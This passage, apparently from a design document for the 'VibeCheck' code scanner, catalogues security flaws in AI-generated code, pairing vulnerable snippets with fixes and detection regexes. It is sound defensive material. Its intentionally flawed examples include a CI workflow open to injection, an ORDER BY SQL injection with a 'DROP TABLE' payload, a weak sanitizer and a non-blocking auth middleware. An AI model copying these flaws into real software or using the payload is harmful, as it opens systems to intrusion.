^(?!.*AS\s).*FROM  # No multi-stage build
```

---

### VC-060: CI/CD Security Gaps

**CWE Mapping:** CWE-269 (Improper Privilege Management)
**Severity:** HIGH
**Languages affected:** YAML (GitHub Actions, GitLab CI, etc.)
**AI tools known to produce this:** All major AI tools

#### Vulnerable Code Examples

```yaml
# GitHub Actions with overly permissive token
name: CI
on: [push, pull_request]

permissions: write-all  # DANGEROUS: gives full repo access

jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: echo "${{ github.event.issue.body }}"  # Injection via issue body!
      - run: npm install && npm test
```

#### Correct/Fixed Code Examples

```yaml
name: CI
on:
  push:
    branches: [main]
  pull_request:
    branches: [main]

permissions:
  contents: read  # Minimum necessary

jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - name: Setup Node
        uses: actions/setup-node@v4
        with:
          node-version: '20'
          cache: 'npm'
      - run: npm ci
      - run: npm test
```

#### Detection Strategy

**Regex:**
```
permissions:\s*write-all
\$\{\{\s*github\.event\.(issue|pull_request|comment)\.body\s*\}\}
```

---

## Category 12: Business Logic & Architecture

### VC-061: Client-Side Trust for Authorization

**CWE Mapping:** CWE-602 (Client-Side Enforcement of Server-Side Security)
**Severity:** CRITICAL
**CVSS v3.1 Estimate:** 8.1-9.8
**Prevalence in AI code:** Enrichlead incident: 100% AI-written app bypassed via browser console
**Languages affected:** JavaScript (React, Vue, Angular)

#### Why AI Produces This

AI generates frontend code that looks complete — role-based UI, hidden admin features, price calculations — all in the client. The model focuses on "making it work in the UI" without considering that client-side logic can be trivially modified.

#### Vulnerable Code Examples

```javascript
// Pattern 1: Client-side role check
function AdminPanel() {
  const user = useAuth();
  if (user.role !== 'admin') return <Redirect to="/" />;
  // The API behind this page has NO server-side role check
  return <AdminDashboard />;
}

// Pattern 2: Client-side pricing
function Checkout({ cart }) {
  const total = cart.items.reduce((sum, item) => sum + item.price * item.qty, 0);
  const handleSubmit = async () => {
    await api.post('/api/orders', {
      items: cart.items,
      total: total  // Server trusts this client-calculated total!
    });
  };
}

// Pattern 3: Client-side feature gating
const isPremium = user.subscription === 'premium';
if (isPremium) {
  // Premium features rendered — but API doesn't check subscription
}
```

#### Correct/Fixed Code Examples

```javascript
// Server-side pricing (backend)
app.post('/api/orders', authMiddleware, async (req, res) => {
  const { items } = req.body;
  // Recalculate total server-side from database prices
  let total = 0;
  for (const item of items) {
    const product = await Product.findById(item.productId);
    if (!product) return res.status(400).json({ error: 'Invalid product' });
    total += product.price * item.quantity;
  }
  const order = await Order.create({
    userId: req.user.id,
    items,
    total  // Server-calculated total
  });
  res.json(order);
});
```

#### Detection Strategy

**Patterns to look for:**
- Price/total calculations in frontend code that are sent to backend without recalculation
- Role checks only in frontend components without corresponding backend middleware
- Feature flags checked only in React/Vue/Angular without backend enforcement

---

### VC-062: Missing Idempotency on Financial Endpoints

**CWE Mapping:** CWE-841 (Improper Enforcement of Behavioral Workflow)
**Severity:** HIGH
**CVSS v3.1 Estimate:** 6.5-8.1
**Languages affected:** All web languages

#### Vulnerable Code Examples

```javascript
// Double-submission causes double charge
app.post('/api/payments', authMiddleware, async (req, res) => {
  const { amount, recipientId } = req.body;
  await transferFunds(req.user.id, recipientId, amount);
  res.json({ success: true });
  // No idempotency key — retry/double-click = double charge
});
```

#### Correct/Fixed Code Examples

```javascript
app.post('/api/payments', authMiddleware, async (req, res) => {
  const { amount, recipientId, idempotencyKey } = req.body;

  if (!idempotencyKey) {
    return res.status(400).json({ error: 'Idempotency key required' });
  }

  // Check if this operation already completed
  const existing = await Payment.findOne({ where: { idempotencyKey } });
  if (existing) {
    return res.json(existing.result);  // Return cached result
  }

  const result = await transferFunds(req.user.id, recipientId, amount);
  await Payment.create({ idempotencyKey, result, userId: req.user.id });
  res.json(result);
});
```

---

### VC-063: Missing Audit Logging

**CWE Mapping:** CWE-778 (Insufficient Logging)
**Severity:** MEDIUM
**Languages affected:** All web languages

#### Vulnerable Code Examples

```python
# Admin operations with no audit trail
@app.route('/admin/delete-user/<int:user_id>', methods=['DELETE'])
@admin_required
def delete_user(user_id):
    user = User.query.get_or_404(user_id)
    db.session.delete(user)
    db.session.commit()
    return jsonify({'success': True})
    # No record of who deleted what, when, or why
```

#### Correct/Fixed Code Examples

```python
@app.route('/admin/delete-user/<int:user_id>', methods=['DELETE'])
@admin_required
def delete_user(user_id):
    user = User.query.get_or_404(user_id)

    # Audit log BEFORE the action
    audit_log.info('user_deletion', {
        'action': 'delete_user',
        'target_user_id': user_id,
        'target_email': user.email,
        'performed_by': current_user.id,
        'performed_by_email': current_user.email,
        'ip_address': request.remote_addr,
        'timestamp': datetime.utcnow().isoformat()
    })

    db.session.delete(user)
    db.session.commit()
    return jsonify({'success': True})
```

---

## Summary Table

| ID | Pattern | CWE | Severity | Prevalence | Auto-Fix | Languages |
|----|---------|-----|----------|------------|----------|-----------|
| VC-001 | SQL Injection (string concat) | CWE-89 | CRITICAL | 20% fail rate (Veracode); 5.1x vs control (Perry) | Partial | Py, JS, Java, Go |
| VC-002 | SQL Injection (f-string/template) | CWE-89 | CRITICAL | Sub-pattern of VC-001; #1 Python SQLi pattern | Yes | Py, JS, Ruby |
| VC-003 | SQL Injection (ORM raw) | CWE-89 | HIGH | Common in Django/SQLAlchemy/Sequelize | Partial | Py, JS, Ruby, Java |
| VC-004 | NoSQL Injection | CWE-943 | HIGH | Common in MongoDB code | Yes | JS, Py |
| VC-005 | OS Command Injection | CWE-78 | CRITICAL | 6.21% of weaknesses; 100% in C (Pearce) | Partial | Py, JS, Java, Go |
| VC-006 | Code Injection (eval/exec) | CWE-94 | CRITICAL | 9.87% — 2nd most common (Fu) | Partial | Py, JS, PHP |
| VC-007 | LDAP Injection | CWE-90 | HIGH | Lower frequency, high impact | Yes | Py, Java |
| VC-008 | XXE Injection | CWE-611 | HIGH | Universal in XML parsing code | Yes | Py, Java, JS |
| VC-009 | SSTI | CWE-1336 | CRITICAL | Less frequent, extremely dangerous | Partial | Py, JS |
| VC-010 | Header/CRLF Injection | CWE-113 | MEDIUM | Lower frequency | Yes | Py, JS |
| VC-011 | Log Injection | CWE-117 | MEDIUM | **88% fail rate** (Veracode) — worst category | Yes | All |
| VC-012 | XSS (dangerouslySetInnerHTML) | CWE-79 | HIGH | 86% fail rate (Veracode); 9.55% (Fu) | Yes | JS (React) |
| VC-013 | XSS (Vue v-html) | CWE-79 | HIGH | Common in Vue code | Yes | JS (Vue) |
| VC-014 | XSS (Angular bypass) | CWE-79 | HIGH | Common in Angular code | Partial | TS (Angular) |
| VC-015 | XSS (innerHTML) | CWE-79 | HIGH | Common in vanilla JS/jQuery | Partial | JS |
| VC-016 | XSS (document.write) | CWE-79 | HIGH | Less common but critical | Yes | JS |
| VC-017 | XSS (missing encoding) | CWE-79 | HIGH | Common in server-rendered HTML | Yes | Py, JS, Go |
| VC-018 | Hardcoded Credentials | CWE-798 | CRITICAL | 2.55% (Fu); ubiquitous | Partial | All |
| VC-019 | Weak Password Hashing | CWE-327/916 | HIGH | Common; DeepSeek defaults to MD5 | Yes | All |
| VC-020 | Missing Auth on Routes | CWE-306 | CRITICAL | Universal per DryRun 2026 | Partial | All web |
| VC-021 | Insecure JWT | CWE-345/347 | HIGH | 6 JWT CVEs in 2025 | Partial | JS, Py, Java |
| VC-022 | Missing CSRF | CWE-352 | HIGH | Common in SPA+API | Partial | Py, JS, Java |
| VC-023 | Insecure Cookies | CWE-614/1004 | MEDIUM | Very common | Yes | JS, Py |
| VC-024 | Broken Session Mgmt | CWE-384 | MEDIUM | Common | Partial | All web |
| VC-025 | Insecure Random | CWE-330 | HIGH | **18.15% — #1 most common** (Fu) | Yes | JS, Py, Java |
| VC-026 | Weak Encryption | CWE-327 | HIGH | Common | Yes | All |
| VC-027 | Hardcoded IVs | CWE-329 | HIGH | Common | Yes | All |
| VC-028 | ECB Mode | CWE-327 | MEDIUM | Less common | Yes | All |
| VC-029 | Disabled TLS | CWE-295 | HIGH | Common in dev code | Yes | Py, JS, Go |
| VC-030 | Path Traversal | CWE-22 | HIGH | 4.62% (Fu) | Partial | All |
| VC-031 | Insecure File Upload | CWE-434 | HIGH | Common | Partial | All web |
| VC-032 | Insecure Deserialization | CWE-502 | CRITICAL | Less common but devastating | Partial | Py, Java, JS |
| VC-033 | ReDoS | CWE-1333 | MEDIUM | Common in validation code | Partial | JS, Py |
| VC-034 | Mass Assignment | CWE-915 | HIGH | Common | Yes | JS, Py, Ruby |
| VC-035 | Missing Rate Limiting | CWE-770 | MEDIUM | Defined but not connected (DryRun) | Partial | All web |
| VC-036 | Hallucinated Packages | CWE-829 | CRITICAL | **19.7%** of all packages (USENIX) | Partial | JS, Py, Rust |
| VC-037 | Vulnerable Dependencies | CWE-1104 | MEDIUM-HIGH | 44-49% of AI deps (Endor Labs) | Partial | All |
| VC-038 | Excessive Dependencies | CWE-1104 | LOW | Common | Partial | JS, Py |
| VC-039 | Swallowed Exceptions | CWE-390 | MEDIUM | 1.75% (Fu); common in async | Partial | All |
| VC-040 | Sensitive Data in Errors | CWE-209 | MEDIUM | Common | Yes | All |
| VC-041 | Missing Async Error Handling | CWE-755 | MEDIUM | Very common in Node.js | Yes | JS |
| VC-042 | DB Connection Leaks | CWE-772 | MEDIUM | 4.62% (Fu) | Yes | Py, JS, Java |
| VC-043 | File Handle Leaks | CWE-772 | LOW | Common in Python | Yes | Py, Java |
| VC-044 | Memory Leaks | CWE-401 | MEDIUM | Common in React | Partial | JS |
| VC-045 | Missing HTTP Timeouts | CWE-400 | MEDIUM | Very common | Yes | All |
| VC-046 | Non-Atomic Read-Modify-Write | CWE-362 | HIGH | Common in AI code | Partial | All |
| VC-047 | TOCTOU Race Conditions | CWE-367 | MEDIUM | Less common | No | All |
| VC-048 | Permissive CORS | CWE-942 | HIGH | Extremely common | Yes | All web |
| VC-049 | Debug Mode | CWE-215/489 | MEDIUM | Common in Django/Flask | Yes | Py, JS |
| VC-050 | Missing Security Headers | CWE-693 | MEDIUM | Nearly universal | Yes | All web |
| VC-051 | Exposed Sensitive Files | CWE-538 | HIGH | Common | Yes | JS |
| VC-052 | Listening on 0.0.0.0 | CWE-668 | LOW | Common | Yes | All |
| VC-053 | Hallucinated APIs | CWE-676 | MEDIUM | Common | No | All |
| VC-054 | Outdated API Patterns | CWE-477 | LOW | Common | No | All |
| VC-055 | Tautological Tests | N/A | MEDIUM | Endemic in AI tests | No | All |
| VC-056 | N+1 Query Patterns | CWE-400 | MEDIUM | **8x more common** (CodeRabbit) | Partial | Py, JS, Ruby, Java |
| VC-057 | Missing Null Checks | CWE-476 | LOW | Common | Partial | JS, Py |
| VC-058 | Quadratic Algorithms | CWE-407 | MEDIUM | Common | No | All |
| VC-059 | Dockerfile Anti-Patterns | CWE-250 | MEDIUM | Universal in AI Dockerfiles | Yes | Docker |
| VC-060 | CI/CD Security Gaps | CWE-269 | HIGH | Common | Partial | YAML |
| VC-061 | Client-Side Trust | CWE-602 | CRITICAL | Enrichlead incident | No | JS |
| VC-062 | Missing Idempotency | CWE-841 | HIGH | Common in financial code | Partial | All web |
| VC-063 | Missing Audit Logging | CWE-778 | MEDIUM | Common | Partial | All web |

---

## Priority Implementation Order

Ranked by **(severity x prevalence x detection feasibility)**:

### Tier 1 — Implement First (Highest Impact)

1. **VC-025: Insufficiently Random Values** — #1 most common (18.15%), HIGH severity, highly automatable detection and fix
2. **VC-011: Log Injection** — 88% failure rate, MEDIUM severity, highly automatable
3. **VC-001/002: SQL Injection (concat/f-string)** — CRITICAL severity, 20% failure rate, well-understood detection
4. **VC-018: Hardcoded Credentials** — CRITICAL severity, ubiquitous, regex-detectable
5. **VC-012: XSS (dangerouslySetInnerHTML)** — 86% failure rate, HIGH severity, single regex pattern
6. **VC-020: Missing Auth on Routes** — CRITICAL severity, universal per DryRun, detectable via AST
7. **VC-036: Hallucinated Packages** — CRITICAL severity, 19.7% prevalence, registry verification
8. **VC-048: Permissive CORS** — HIGH severity, extremely common, simple regex

### Tier 2 — Implement Second

9. **VC-005: OS Command Injection** — CRITICAL severity, 100% in C scenarios, detectable
10. **VC-006: Code Injection (eval)** — CRITICAL severity, 9.87%, simple AST/regex
11. **VC-019: Weak Password Hashing** — HIGH severity, common, context-dependent detection
12. **VC-021: Insecure JWT** — HIGH severity, 6 CVEs in 2025, AST-detectable
13. **VC-029: Disabled TLS** — HIGH severity, simple regex
14. **VC-049: Debug Mode** — MEDIUM severity, universal, single regex
15. **VC-050: Missing Security Headers** — MEDIUM severity, universal, absence detection
16. **VC-055: Tautological Tests** — MEDIUM severity, endemic, AST-detectable
17. **VC-056: N+1 Queries** — MEDIUM severity, 8x more common, pattern-detectable

### Tier 3 — Implement Third

18. **VC-030: Path Traversal** — HIGH severity, 4.62%, data flow needed
19. **VC-032: Insecure Deserialization** — CRITICAL severity, less common, simple regex
20. **VC-008: XXE** — HIGH severity, XML-specific, absence detection
21. **VC-034: Mass Assignment** — HIGH severity, common, regex-detectable
22. **VC-039: Swallowed Exceptions** — MEDIUM severity, common, AST pattern
23. **VC-041: Missing Async Error Handling** — MEDIUM severity, very common in Node.js
24. **VC-059: Dockerfile Anti-Patterns** — MEDIUM severity, universal, regex-detectable
25. **VC-060: CI/CD Security Gaps** — HIGH severity, common, regex-detectable

### Tier 4 — Implement Later

26-63. Remaining patterns in order of decreasing (severity x prevalence x feasibility)

---

## Pattern Chains

Patterns commonly appear together in AI-generated code. Detecting one should trigger scanning for the others.

### Chain 1: "The Unauthenticated Data Breach" (CRITICAL)
```
VC-020 (Missing Auth) + VC-001 (SQLi) + VC-040 (Sensitive Error Data)
```
Unauthenticated endpoint with SQL injection that leaks database structure in error messages. Found in AI-generated admin panels and API endpoints.

### Chain 2: "The Credential Catastrophe" (CRITICAL)
```
VC-018 (Hardcoded Creds) + VC-021 (Insecure JWT) + VC-029 (No TLS)
```
Hardcoded JWT secret, no algorithm enforcement, and disabled TLS verification. Common in AI-generated authentication systems.

### Chain 3: "The Supply Chain Bomb" (CRITICAL)
```
VC-036 (Hallucinated Packages) + VC-037 (Vulnerable Deps) + VC-060 (CI/CD Gaps)
```
Hallucinated package installed via overly-permissive CI/CD pipeline. The PhantomRaven attack exploited exactly this chain.

### Chain 4: "The Client-Side Illusion" (HIGH)
```
VC-061 (Client-Side Trust) + VC-020 (Missing Auth) + VC-048 (Permissive CORS)
```
Frontend-only authorization + unauthenticated API + wildcard CORS. The Enrichlead failure pattern.

### Chain 5: "The XSS Pipeline" (HIGH)
```
VC-012 (dangerouslySetInnerHTML) + VC-023 (Insecure Cookies) + VC-050 (No CSP)
```
Unsanitized HTML rendering + accessible cookies + no Content-Security-Policy = complete session hijack.

### Chain 6: "The Performance Time Bomb" (MEDIUM)
```
VC-056 (N+1 Queries) + VC-058 (Quadratic Algorithms) + VC-045 (No Timeouts)
```
Inefficient queries + quadratic processing + no timeouts = cascading failure at scale.

### Chain 7: "The Silent Failure" (MEDIUM)
```
VC-039 (Swallowed Exceptions) + VC-041 (Missing Async Error Handling) + VC-055 (Tautological Tests)
```
Errors silently swallowed, async errors unhandled, and tests that don't catch any of it.

### Chain 8: "The Docker Exposure" (HIGH)
```
VC-059 (Dockerfile Anti-Patterns) + VC-051 (Exposed Files) + VC-049 (Debug Mode) + VC-052 (0.0.0.0)
```
Container running as root, serving the entire directory including .env, with debug mode on, listening on all interfaces.

---

## Appendix A: Tools That Already Detect Some Patterns

| Tool | Patterns Covered | Gaps (What VibeCheck Adds) |
|------|-----------------|---------------------------|
| **ESLint** (security plugins) | Math.random, eval, innerHTML | Missing: context-aware detection, "almost right" patterns, framework-specific |
| **Semgrep** | SQLi, XSS, hardcoded secrets, weak crypto | Missing: N+1 queries, tautological tests, hallucinated packages, business logic |
| **Bandit** (Python) | eval, exec, pickle, weak hash, shell=True | Missing: ORM raw queries, SSTI, Django-specific, test quality |
| **SonarQube** | Broad CWE coverage | Missing: AI-specific patterns (VC-053-058), supply chain, Dockerfile |
| **CodeQL** | Taint analysis, injection, XSS | Missing: AI-specific patterns, business logic, config issues |
| **TruffleHog/GitGuardian** | Hardcoded secrets | Missing: env var with hardcoded fallback, test fixture secrets |
| **npm audit / pip-audit** | Known vulnerable dependencies | Missing: hallucinated packages, deprecated packages, excessive deps |

**VibeCheck's unique value proposition:** Patterns VC-020 (missing auth — contextual), VC-036 (hallucinated packages), VC-053-058 (AI-specific quality patterns), VC-055 (tautological tests), VC-061 (client-side trust), and the "almost right" variations of traditional vulnerabilities that existing tools miss.

---

## Appendix B: Source Bibliography

### Academic Papers
- Fu, Y. et al. "Security Weaknesses of Copilot-Generated Code in GitHub Projects." ACM TOSEM, 2025. arXiv:2310.02059v4.
- Pearce, H. et al. "Asleep at the Keyboard? Assessing the Security of GitHub Copilot's Code Contributions." IEEE S&P, 2022. arXiv:2108.09293.
- Perry, N. et al. "Do Users Write More Insecure Code with AI Assistants?" IEEE S&P, 2023.
- Gao, R. et al. "A Survey of Bugs in AI-Generated Code." arXiv:2512.05239, Dec 2025.
- Spracklen, J. et al. "We Have a Package for You! A Comprehensive Analysis of Package Hallucinations by Code Generating LLMs." USENIX Security, 2025. arXiv:2406.10279.
- Vero, M. et al. "BaxBench: Can LLMs Generate Correct and Secure Backends?" arXiv:2502.11844v3, Feb 2025.
- Tihanyi, N. et al. "The FormAI Dataset: Generative AI in Software Security." PROMISE, 2023. arXiv:2307.02192.
- Ji, J. et al. "Cybersecurity Risks of AI-Generated Code." CSET Georgetown, Nov 2024.
- Hamer, S. et al. "Just Another Copy and Paste? Comparing Security Vulnerabilities of ChatGPT Generated Code and StackOverflow Answers." IEEE SPW, 2024. arXiv:2403.15600.

### Industry Reports
- Veracode. "2025 GenAI Code Security Report." 2025.
- CodeRabbit. "State of AI vs Human Code Generation Report." Dec 2025.
- Aikido Security. "State of AI in Security & Development 2026." 2026.
- DryRun Security. "Agentic Coding Report." Mar 2026.
- Endor Labs. "2025 State of Dependency Management Report." 2025.
- Terra Security. "Findings on AI-Driven Application Security." Feb 2026.
- Cisco. "State of AI Security 2026." Feb 2026.
- SonarSource. "State of Code Developer Survey." 2026.
- Stack Overflow. "2025 Developer Survey." Dec 2025.
- METR. "Measuring the Impact of Early 2025 AI Models on Software Development." Jul 2025.
- GitClear. "AI Copilot Code Quality 2025." 2025.
- CrowdStrike. "Hidden Vulnerabilities in AI-Coded Software (DeepSeek-R1)." 2025.
- Pillar Security. "State of Attacks on GenAI." 2024.
- Backslash Security. "LLM Code Security Research." 2025.
- Snyk. "AI Code Security Report." 2025-2026.

### Real-World Incidents
- Endor Labs. "The Return of PhantomRaven." Mar 2026.
- Aikido Security. "Agent Skills Are Spreading Hallucinated npx Commands (react-codeshift)." Jan 2026.
- Check Point Research. "Caught in the Hook: RCE and API Token Exfiltration through Claude Code." Feb 2026. CVE-2025-59536, CVE-2026-21852.
- Antiy Labs. "ClawHavoc: Large-Scale Poisoning Campaign Targeting OpenClaw." Feb 2026.
- Orca Security. "RoguePilot: GitHub Copilot Vulnerability." Feb 2026.
- Pillar Security. "Rules File Backdoor Attack on Copilot and Cursor." Mar 2025.
- Marzouk, A. "IDEsaster: 30+ Flaws in AI Coding Tools." Dec 2025. 24 CVEs.
- AIM Security / Check Point. "CurXecute and MCPoison." Aug 2025. CVE-2025-54135, CVE-2025-54136.
- Lakera. "Cursor Vulnerability CVE-2025-59944." 2025.

### Security Frameworks
- OWASP. "Top 10 for LLM Applications 2025."
- OWASP. "Top 10 for Agentic Applications 2026."
- MITRE. "CWE Top 25 Most Dangerous Software Weaknesses 2024."
- NIST. "AI 600-1: Artificial Intelligence Risk Management Framework."

---

*This document is the foundation of VibeCheck. Every detection rule traces back to a pattern documented here, with evidence from academic research, industry reports, and real-world incidents.*

---

## Appendix C: "Almost Right" Variations — The Hardest Patterns to Catch

These are the patterns that make VibeCheck uniquely valuable. They look correct to humans and existing linters but contain subtle, exploitable flaws. Cory Doctorow calls this "bug steganography" — defects carefully blended with correct code.

### C.1: SQL Injection — Parameterized Except One Field

The most dangerous SQLi pattern: most of the query is parameterized correctly, but one dynamic element (ORDER BY, LIMIT, table name) is interpolated.

**Python (Django):**
```python
def search_users(request):
    name = request.GET.get('name', '')
    sort = request.GET.get('sort', 'id')
    direction = request.GET.get('dir', 'ASC')

    # Looks safe — uses parameterized query for name
    users = User.objects.raw(
        f"SELECT * FROM auth_user WHERE name LIKE %s ORDER BY {sort} {direction}",
        [f"%{name}%"]
    )
    # sort and direction are NOT parameterized — SQLi via ORDER BY
    # Attack: sort=id; DROP TABLE auth_user; --
    return render(request, 'users.html', {'users': users})
```

**Fix:**
```python
ALLOWED_SORT_COLUMNS = {'id', 'name', 'email', 'created_at'}
ALLOWED_DIRECTIONS = {'ASC', 'DESC'}

def search_users(request):
    name = request.GET.get('name', '')
    sort = request.GET.get('sort', 'id')
    direction = request.GET.get('dir', 'ASC').upper()

    if sort not in ALLOWED_SORT_COLUMNS:
        sort = 'id'
    if direction not in ALLOWED_DIRECTIONS:
        direction = 'ASC'

    users = User.objects.raw(
        f"SELECT * FROM auth_user WHERE name LIKE %s ORDER BY {sort} {direction}",
        [f"%{name}%"]
    )
    return render(request, 'users.html', {'users': users})
```

**Detection:** Look for parameterized queries that still contain f-string interpolation for non-value parts (ORDER BY, GROUP BY, LIMIT, table names, column names).

### C.2: Authentication — Timing Side Channel

AI generates string comparison for tokens/passwords that leaks information via timing.

```python
def verify_api_key(provided_key):
    expected_key = os.environ['API_KEY']
    return provided_key == expected_key  # Timing attack!
    # == compares character by character and short-circuits
    # Attacker can determine the key one character at a time
```

**Fix:**
```python
import hmac

def verify_api_key(provided_key):
    expected_key = os.environ['API_KEY']
    return hmac.compare_digest(provided_key.encode(), expected_key.encode())
    # Constant-time comparison — same duration regardless of where mismatch occurs
```

```javascript
const crypto = require('crypto');

function verifyApiKey(provided, expected) {
  const a = Buffer.from(provided);
  const b = Buffer.from(expected);
  if (a.length !== b.length) return false;
  return crypto.timingSafeEqual(a, b);
}
```

**Detection:**
```
# Look for == or === comparison on security tokens
(?:api[_-]?key|token|secret|password|hash)\s*===?\s*
(?:api[_-]?key|token|secret|password|hash).*==\s*
```

### C.3: JWT — RS256/HS256 Algorithm Confusion

The most sophisticated JWT attack. App uses RS256 (asymmetric), attacker sends HS256 token signed with the public key.

```javascript
// VULNERABLE: No algorithm enforcement
const jwt = require('jsonwebtoken');
const publicKey = fs.readFileSync('public.pem');

function verifyToken(token) {
  return jwt.verify(token, publicKey);
  // If attacker sends HS256 token, the library uses publicKey as HMAC secret
  // Since publicKey is... public, attacker can forge valid tokens
}
```

**Fix:**
```javascript
function verifyToken(token) {
  return jwt.verify(token, publicKey, {
    algorithms: ['RS256']  // ONLY accept RS256
  });
}
```

### C.4: XSS — Sanitized But With Allowed Attributes

```javascript
// Sanitizes tags but allows event handlers
const clean = DOMPurify.sanitize(html, {
  ALLOWED_TAGS: ['img', 'a', 'div', 'span', 'p'],
  ALLOWED_ATTR: ['src', 'href', 'class', 'style', 'onload', 'onerror']
  // onload and onerror are XSS vectors!
});
```

**Fix:** Never allow `on*` attributes:
```javascript
const clean = DOMPurify.sanitize(html, {
  ALLOWED_TAGS: ['img', 'a', 'div', 'span', 'p'],
  ALLOWED_ATTR: ['src', 'href', 'class'],
  FORBID_ATTR: ['style', 'onload', 'onerror', 'onclick', 'onmouseover']
});
```

### C.5: CORS — Regex Origin Validation That's Too Permissive

```javascript
app.use(cors({
  origin: (origin, callback) => {
    // Intended: only allow *.example.com
    if (/example\.com$/.test(origin)) {
      callback(null, true);
    } else {
      callback(new Error('Not allowed'));
    }
  },
  credentials: true
}));
// Attack: evil-example.com matches the regex!
// Also matches: notexample.com, hackexample.com
```

**Fix:**
```javascript
app.use(cors({
  origin: (origin, callback) => {
    // Anchor to start with protocol and optional subdomain
    if (/^https:\/\/([a-z0-9-]+\.)*example\.com$/.test(origin)) {
      callback(null, true);
    } else {
      callback(new Error('Not allowed'));
    }
  },
  credentials: true
}));
```

### C.6: Rate Limiting — Applied But Bypassable

```javascript
const rateLimit = require('express-rate-limit');

const limiter = rateLimit({
  windowMs: 15 * 60 * 1000,
  max: 100,
  // Default: keyGenerator uses req.ip
});

app.use('/api/', limiter);

// Problem: behind a reverse proxy, req.ip is always the proxy's IP
// ALL users share the same rate limit bucket!
// Or: attacker rotates X-Forwarded-For header to bypass
```

**Fix:**
```javascript
// Trust the proxy but validate
app.set('trust proxy', 1); // Trust first proxy only

const limiter = rateLimit({
  windowMs: 15 * 60 * 1000,
  max: 100,
  standardHeaders: true,
  legacyHeaders: false,
  keyGenerator: (req) => {
    // Use authenticated user ID when available, fall back to IP
    return req.user?.id || req.ip;
  }
});
```

### C.7: Password Reset — Predictable Token

```python
import hashlib
import time

def generate_reset_token(user_email):
    # Looks complex but is entirely predictable
    timestamp = str(int(time.time()))
    raw = f"{user_email}:{timestamp}"
    token = hashlib.sha256(raw.encode()).hexdigest()
    return token
    # Attacker who knows the email and approximate time can brute-force
    # Only ~3600 possible tokens per hour to try
```

**Fix:**
```python
import secrets

def generate_reset_token(user_email):
    return secrets.token_urlsafe(32)  # 256 bits of entropy
```

### C.8: File Upload — Checks Extension But Not Content

```python
ALLOWED_EXTENSIONS = {'png', 'jpg', 'jpeg', 'gif'}

def upload_file(file):
    ext = file.filename.rsplit('.', 1)[-1].lower()
    if ext not in ALLOWED_EXTENSIONS:
        raise ValueError("Invalid file type")
    file.save(os.path.join('uploads', file.filename))
    # Problem 1: Only checks extension, not actual content
    # A PHP shell named "malware.php.jpg" might be executed
    # Problem 2: Uses original filename (path traversal)
    # Problem 3: No size limit
```

### C.9: Auth Middleware — Applied But Doesn't Block

```javascript
// Middleware checks auth but doesn't stop execution on failure
function authMiddleware(req, res, next) {
  const token = req.headers.authorization?.split(' ')[1];
  if (token) {
    try {
      req.user = jwt.verify(token, process.env.JWT_SECRET);
    } catch (e) {
      console.error('Invalid token');
      // Falls through! No return, no next(error)
    }
  }
  next(); // ALWAYS calls next, even without valid auth
}

// Route handler assumes req.user is always set
app.get('/api/profile', authMiddleware, (req, res) => {
  res.json(req.user); // undefined if auth failed
});
```

**Fix:**
```javascript
function authMiddleware(req, res, next) {
  const token = req.headers.authorization?.split(' ')[1];
  if (!token) {
    return res.status(401).json({ error: 'No token provided' });
  }
  try {
    req.user = jwt.verify(token, process.env.JWT_SECRET, {
      algorithms: ['HS256']
    });
    next();
  } catch (e) {
    return res.status(401).json({ error: 'Invalid token' });
  }
}
```

### C.10: Encryption — Encrypt But Don't Authenticate

```python
from Crypto.Cipher import AES

def encrypt(plaintext, key):
    iv = os.urandom(16)
    cipher = AES.new(key, AES.MODE_CBC, iv)
    padded = pad(plaintext, AES.block_size)
    ciphertext = cipher.encrypt(padded)
    return iv + ciphertext
    # AES-CBC without HMAC — vulnerable to padding oracle attack
    # Attacker can decrypt ciphertext without knowing the key
```

**Fix:**
```python
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

def encrypt(plaintext, key):
    aesgcm = AESGCM(key)  # 256-bit key
    nonce = os.urandom(12)
    ciphertext = aesgcm.encrypt(nonce, plaintext, None)
    return nonce + ciphertext  # GCM provides authentication
```

---

## Appendix D: Detection Implementation Architecture

### Recommended Detection Pipeline

```
Source Code
    │
    ▼
┌──────────────┐
│  Fast Pass    │  Regex-based scanning for high-confidence patterns
│  (< 100ms)   │  Catches: VC-018, VC-025, VC-029, VC-049, VC-011
└──────┬───────┘
       │
       ▼
┌──────────────┐
│  AST Pass     │  Language-specific AST analysis
│  (< 5s)      │  Catches: VC-001-006, VC-012-015, VC-019-021, VC-039
└──────┬───────┘
       │
       ▼
┌──────────────┐
│  Semantic     │  Data flow analysis, context-aware detection
│  (< 30s)     │  Catches: VC-020 (missing auth), VC-034, VC-055, VC-056
└──────┬───────┘
       │
       ▼
┌──────────────┐
│  Registry     │  Package registry verification
│  (< 60s)     │  Catches: VC-036, VC-037, VC-038
└──────┬───────┘
       │
       ▼
┌──────────────┐
│  Config       │  Dockerfile, CI/CD, deployment config analysis
│  (< 5s)      │  Catches: VC-048-052, VC-059, VC-060
└──────────────┘
```

### Language-Specific AST Libraries

| Language | AST Library | Speed | Notes |
|----------|------------|-------|-------|
| Python | `ast` (stdlib) | Fast | Built-in, reliable |
| JavaScript/TypeScript | `@babel/parser` or `typescript` | Fast | Handles JSX, TS |
| Java | `javaparser` or Tree-sitter | Medium | Full type info with javaparser |
| Go | `go/ast` (stdlib) | Fast | Built-in, reliable |
| Ruby | `parser` gem or Tree-sitter | Medium | |
| Multi-language | Tree-sitter | Fast | Unified API across languages |

### Severity Scoring Algorithm

```
base_severity = pattern.severity_score  # From CWE/CVSS

# Context multipliers
if in_auth_function: multiply(1.5)
if in_financial_operation: multiply(1.5)
if handles_pii: multiply(1.3)
if in_admin_endpoint: multiply(1.3)
if no_auth_middleware: multiply(1.5)
if publicly_accessible_route: multiply(1.2)

# Context reducers
if in_test_file: multiply(0.3)
if behind_vpn_or_internal: multiply(0.7)
if read_only_operation: multiply(0.7)

final_severity = min(base_severity * multipliers, 10.0)
```

### False Positive Reduction Strategy

1. **Test file exclusion**: Skip `test_*.py`, `*.test.js`, `*_test.go`, `spec/**`
2. **Comment/documentation exclusion**: Skip code inside doc comments or markdown
3. **Configuration file context**: `DEBUG=True` in `.env.example` is fine; in `settings.py` is not
4. **Import context**: `import hashlib` for file checksums vs password hashing
5. **Variable naming context**: `Math.random()` for `shuffleCards()` vs `generateToken()`
6. **Flow analysis**: Trace user input through sanitization functions before flagging injection
7. **Framework awareness**: Django's ORM `.filter()` is safe; `.raw()` with interpolation is not

---

## Appendix E: CWE Quick Reference for AI Code Patterns

